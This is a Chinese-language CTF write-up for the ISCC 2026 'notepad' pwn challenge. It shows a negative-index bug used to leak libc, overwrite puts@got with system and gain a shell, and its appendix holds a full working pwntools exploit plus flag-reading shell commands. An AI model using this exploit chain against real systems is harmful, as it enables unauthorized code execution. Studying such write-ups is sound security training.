# notepad

## 题目信息

- 比赛：ISCC 2026
- 分类：pwn
- 难度：EASY
- 同步时间：2026-05-09 12:45:05

## 题目描述

一个简易记事本程序，允许创建和查看笔记。
题目地址：39.96.193.120:10005

## TL;DR

这题是一个固定步长 note 数组的负下标越界读写。最短利用链是先用 view(-1) 从 copy relocation 泄露 libc，再用 create(-5) 覆写 puts@got 为 system，最后通过原本的 view 路径触发 system("sh")，进入 shell 后读取 flag。

## 解题过程

### 步骤 1 - 识别负下标越界窗口

**关键观察**

get_note() 只检查 idx <= 9，没有检查下界，因此负数下标会把 notes 指针回退到数组前方。结合单个 note 步长 0x30，可以把不同负下标映射到 .data/.bss/.got 附近的不同窗口。

**关键命令**

```bash
checksec ./notepad
objdump -d -Mintel ./notepad | sed -n '/<get_note>:/,/^$/p'
objdump -R ./notepad
```

**关键输出**

```text
可以确认 notes 位于 0x35a0，stdin/stdout/stderr copy relocation 和 puts@got/printf@got/read@got 都在数组前方；其中 idx=-1 可读 stdin/stderr，idx=-5 可把 content 后半段压到 puts@got。
```

**补充说明**

这是题目的核心原语：同一套负下标同时给出泄露窗口和定点覆写窗口。

### 步骤 2 - 先泄露 live libc，再确认附件 libc 不匹配

**关键观察**

对 view(-1) 的输出不能按第一个换行截断，因为指针字节里可能天然包含 0x0a。正确做法是按 Name / Content 提示串切分，再把泄露的 FILE 指针补零解析成 64 位地址。随后用其他 GOT 泄露交叉验证，确认远端 libc 与附件提供的 libc.so.6 不一致。

**关键命令**

```bash
name = out.split(b"Name: ", 1)[1].split(b"\nContent: ", 1)[0]
stdin_ptr = u64(name.ljust(8, b"\x00")[:8])
libc_base = stdin_ptr - 0x1ec980
```

**关键输出**

```text
远端稳定泄露 stdin 指针，并且实际匹配的 live 偏移为 _IO_2_1_stdin_=0x1ec980、system=0x52290，而不是附件 libc 的偏移。
```

**补充说明**

如果完全信附件 libc，这条链会表现成“思路正确但远端 system 打偏”。

### 步骤 3 - 覆写 puts@got 为 system 并规避 scanf/read 同步坑

**关键观察**

create(-5) 时，必须先单独发送 idx，再等待 Name 和 Content 提示后分别发送 16 字节 name 与 32 字节 content。否则 scanf 会把后续 payload 提前吸进 stdio 缓冲区，导致 read() 拿不到完整数据。写入时把 name 和 content 前 16 字节都放成 sh\x00，content[16:24] 放入 system 地址，即可把两次 puts 都改成 system。

**关键命令**

```bash
io.sendline(b"1")
io.recvuntil(b"Index: ")
io.sendline(b"-5")
io.recvuntil(b"Name: ")
io.send((b"sh\\x00").ljust(16, b"A"))
io.recvuntil(b"Content: ")
io.send((b"sh\\x00").ljust(16, b"B") + p64(system_addr) + b"C" * 8)
```

**关键输出**

```text
再次调用 view(-5) 时，程序原本的 puts(note) / puts(note+0x10) 会变成 system("sh")。
```

**补充说明**

这题远端还限制了直接执行 cat /flag，只允许 sh 或 /bin/sh，所以最终触发必须先落到 system("sh")。

### 步骤 4 - 进入 shell 后读 flag

**关键观察**

在 system("sh") 成功后，继续通过同一连接向 shell 发送读取 flag 的命令即可。由于远端实际输出会先回显 Name:，最终 proof 里保留最关键的 flag 回显即可。

**关键命令**

```bash
python3 notepad_exp.py
```

**关键输出**

```text
Name: ISCC{87c822a8-9675-46e1-aa71-648bdbca1480}
[+] flag = ISCC{87c822a8-9675-46e1-aa71-648bdbca1480}
```

**补充说明**

EXP 已经内嵌到 WP 附录中，平台侧也会单独存一份可执行脚本。

## 最终验证

使用已验证的 live libc 偏移和提示串同步交互方式运行 EXP，触发 system("sh") 后读取 flag。

**关键命令**

```bash
python3 notepad_exp.py
```

**关键输出**

```text
Name: ISCC{87c822a8-9675-46e1-aa71-648bdbca1480}
[+] flag = ISCC{87c822a8-9675-46e1-aa71-648bdbca1480}
```

## 附录：EXP

```python
#!/usr/bin/env python3
from pwn import *
import re

context.log_level = "info"

HOST = "39.96.193.120"
PORT = 10005

# Remote deployment is not using the attached libc.so.6.
# These offsets match the live target during verification.
REMOTE_IO_STDIN = 0x1EC980
REMOTE_SYSTEM = 0x52290


def menu(io):
    io.recvuntil(b"> ")


def view(io, idx):
    io.sendline(b"2")
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    return io.recvuntil(b"> ")


def create(io, idx, name, content):
    io.sendline(b"1")
    io.recvuntil(b"Index: ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Name: ")
    io.send(name.ljust(16, b"A"))
    io.recvuntil(b"Content: ")
    io.send(content.ljust(32, b"B"))
    io.recvuntil(b"> ")


def leak_libc_base(io):
    out = view(io, -1)
    name = out.split(b"Name: ", 1)[1].split(b"\nContent: ", 1)[0]
    stdin_ptr = u64(name.ljust(8, b"\x00")[:8])
    return stdin_ptr - REMOTE_IO_STDIN


def overwrite_puts_with_system(io, system_addr):
    name = b"sh\x00"
    content = b"sh\x00".ljust(16, b"B") + p64(system_addr) + b"C" * 8
    create(io, -5, name, content)


def get_flag():
    io = remote(HOST, PORT)
    menu(io)

    libc_base = leak_libc_base(io)
    log.info(f"libc base = {hex(libc_base)}")

    system_addr = libc_base + REMOTE_SYSTEM
    log.info(f"system = {hex(system_addr)}")

    overwrite_puts_with_system(io, system_addr)

    io.sendline(b"2")
    io.recvuntil(b"Index: ")
    io.sendline(b"-5")

    io.send(
        b"cat /flag* 2>/dev/null; "
        b"find / -name 'flag*' 2>/dev/null; "
        b"exit\n"
        b"exit\n"
    )

    data = io.recvuntil(b"}", timeout=5)
    io.close()

    text = data.decode("latin-1", errors="ignore")
    print(text)
    m = re.search(r"ISCC\{[^\r\n]+\}", text)
    if m:
        print(f"[+] flag = {m.group(0)}")
    else:
        print("[-] flag not found in output")


if __name__ == "__main__":
    get_flag()
```
